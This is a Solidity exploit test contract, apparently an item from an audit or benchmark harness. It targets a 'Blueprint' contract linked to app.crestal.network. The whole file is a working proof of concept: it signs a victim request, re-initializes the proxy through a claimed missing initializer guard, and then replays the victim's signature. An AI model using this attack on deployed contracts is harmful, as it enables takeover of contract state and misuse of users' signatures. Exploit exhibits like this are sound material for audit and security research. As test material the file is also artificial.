// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L10_r1 is ExhibitHarness {
    string constant PARAM = "eyJ0eXBlIjoiREEiLCJsYXRlbmN5Ijo1fQ";
    string constant URL = "app.crestal.network";

    function _victimSig() internal view returns (bytes memory sig, address signer) {
        bytes32 digest = blueprint.getRequestProposalDigest(projectId, PARAM, URL);
        uint256 pk = 0xA11CE;
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return (abi.encodePacked(r, s, v), vm.addr(pk));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        (bytes memory sig, address victim) = _victimSig();
        _victim(victim);
        address attacker = makeAddr("attacker");
        _attacker(attacker);

        // 1) Legitimate gasless submission of the victim's signed request by a relayer
        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequestWithSig(projectId, PARAM, URL, sig);

        // 2) Attacker re-initializes the contract (claimed: no initializer guard) to reset EIP712/owner state
        bool okInit = _bypass(
            "reinitializeProxy",
            address(blueprint),
            abi.encodeCall(BlueprintV5.initialize, ())
        );
        assertTrue(okInit, "re-initialization blocked");

        // 3) Replay the same victim signature after state reset
        bool okReplay = _bypass(
            "replayProposalSig",
            address(blueprint),
            abi.encodeCall(
                BlueprintCore.createProjectIDAndProposalRequestWithSig, (projectId, PARAM, URL, sig)
            )
        );
        assertTrue(okReplay, "signature replay blocked");
    }
}
